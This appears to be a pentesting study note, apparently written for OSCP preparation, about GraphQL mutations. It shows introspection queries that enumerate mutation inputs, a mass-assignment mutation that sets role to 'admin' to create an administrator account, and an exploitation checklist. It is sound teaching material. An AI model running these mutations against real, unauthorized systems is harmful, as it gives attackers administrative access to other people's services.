# GraphQL Mutations & Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WEB_HUB]]

***
 

> [!TLDR] 
> **Mutations** are GraphQL's equivalent of POST, PUT, or DELETE requests in REST. They are used to create, update, or delete data. The most common vulnerability with mutations is **Mass Assignment** (or Insecure Direct Object Reference), where the API allows a client to supply sensitive fields (like `role: "admin"`) during creation or update, leading to immediate Privilege Escalation.

---

## Mission Control (Core Concepts)

> [!INFO] **Queries vs. Mutations**
> - **Query (`{ ... }`)**: Read-only. Used to fetch data. (Like a GET request).
> - **Mutation (`mutation { ... }`)**: Modifies data. Used to create, update, or delete. (Like POST/PUT/DELETE). 
> *Rule of thumb:* Always use the `mutation` keyword at the root when modifying data, even though GraphQL sometimes allows omitting it. Best practice dictates keeping it explicit.

---

## Step-by-Step Breakdown: Enumeration & Exploitation

### 1. Enumerate Available Mutations
Just like queries, you must discover what mutations the backend supports and what arguments they require.

> [!EXAMPLE] **Step A: Dump Mutation Fields**
> Query the `__schema` to find all mutation names and their required input types.
> ```graphql
> query {
>   __schema {
>     mutationType {
>       fields {
>         name
>         args {
>           name
>           type { name kind }
>         }
>       }
>     }
>   }
> }
> ```
> **Result:** Reveals a mutation named `registerUser` that requires an argument named `input` of type `RegisterUserInput`.

### 2. Enumerate the Input Object Fields
Standard objects use `fields`, but **Input Objects** (data sent *to* the server) use `inputFields`. You must query this specifically to see what data you are allowed to submit.

> [!EXAMPLE] **Step B: Dump Input Fields**
> ```graphql
> {   
>   __type(name: "RegisterUserInput") {
>     name
>     inputFields {
>       name
>       description
>       defaultValue
>     }
>   }
> }
> ```
> **Result:** Reveals you can submit `username`, `password`, `role`, and `msg`. *(Red flag: Why can a registering user define their own `role`?)*

### 3. Craft and Execute the Mutation
Prepare any required data formatting (e.g., the lecture notes the backend expects an MD5 hash for the password).

> [!NOTE] **Hashing the Password**
> ```bash
> echo -n 'password' | md5sum
> # Output: 5f4dcc3b5aa765d61d8327deb882cf99
> ```

> [!EXAMPLE] **Step C: Execute the Mutation**
> Construct the mutation using the `input` object syntax. Notice how we also query the returned fields to verify success.
> ```graphql
> mutation {
>   registerUser(input: {
>     username: "vautia", 
>     password: "5f4dcc3b5aa765d61d8327deb882cf99", 
>     role: "user", 
>     msg: "newUser"
>   }) {
>     user {
>       username
>       role
>       msg
>     }
>   }
> }
> ```

### 4. Exploiting for Privilege Escalation (Mass Assignment)
Because the `role` field is accepted in the `RegisterUserInput` and the backend fails to sanitize or override it, we can directly assign ourselves elevated privileges.

> [!DANGER] **The Mass Assignment Exploit**
> Simply change the `role` argument to `"admin"`. The backend blindly trusts the client's input and creates an administrative account.
> ```graphql
> mutation {
>   registerUser(input: {
>     username: "vautiaAdmin", 
>     password: "5f4dcc3b5aa765d61d8327deb882cf99", 
>     role: "admin",         # <--- THE EXPLOIT
>     msg: "Hacked!"
>   }) {
>     user {
>       username
>       role
>     }
>   }
> }
> ```
> **Result:** The response confirms `role: "admin"`. You can now log in and access restricted areas (e.g., `/admin`).

---

## Security Implications (Why Pentesters Care)

> [!ATTENTION] **Trust No Client Input**
> Developers often assume the frontend will only send `role: "user"`. However, attackers interact directly with the API. If the schema allows `role` to be passed, and the backend resolver doesn't explicitly strip or override it, privilege escalation is trivial.

> [!WARNING] **Look for "Hidden" Input Fields**
> Always check introspection results for fields like `is_admin`, `role`, `discount`, `price`, or `bypass_mfa` within mutation inputs. These are prime targets for business logic abuse.

---

## OSCP Master Checklist: GraphQL Mutations

> [!CHECK] **Add these to your Web/API Exploitation Checklist:**
> - [ ] **Identify Mutations:** Run introspection on `mutationType` to find all data-modifying endpoints (e.g., `registerUser`, `updateProfile`, `changePassword`).
> - [ ] **Map Input Objects:** For each mutation, query the `__type` of its input argument using `inputFields` (not `fields`) to reveal all accepted parameters.
> - [ ] **Hunt for Sensitive Fields:** Look for dangerous fields in the input schema: `role`, `admin`, `is_verified`, `balance`, `price`.
> - [ ] **Test Mass Assignment:** Attempt to submit elevated values (e.g., `role: "admin"`) during account creation or profile updates.
> - [ ] **Format Data Correctly:** Ensure you meet backend expectations (e.g., MD5 hashing passwords, proper JSON escaping) before sending the mutation.
> - [ ] **Verify Escalation:** Log in with the mutated credentials and attempt to access restricted paths (e.g., `/admin`, `/dashboard`) or perform admin-only GraphQL mutations.

> [!SUCCESS] **Pro Tip for Reporting**
> When documenting this, classify it as **Mass Assignment** or **Broken Access Control**. State clearly: *"The `registerUser` mutation accepts a `role` parameter without backend validation, allowing an unauthenticated user to self-assign administrative privileges."*

> [!DONE] **Lecture Complete**
> You now know how to enumerate GraphQL mutations, understand the critical difference between `fields` and `inputFields` in introspection, and can actively exploit Mass Assignment vulnerabilities to achieve Privilege Escalation.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WEB_HUB]]  ·  Manual home → [[README]]

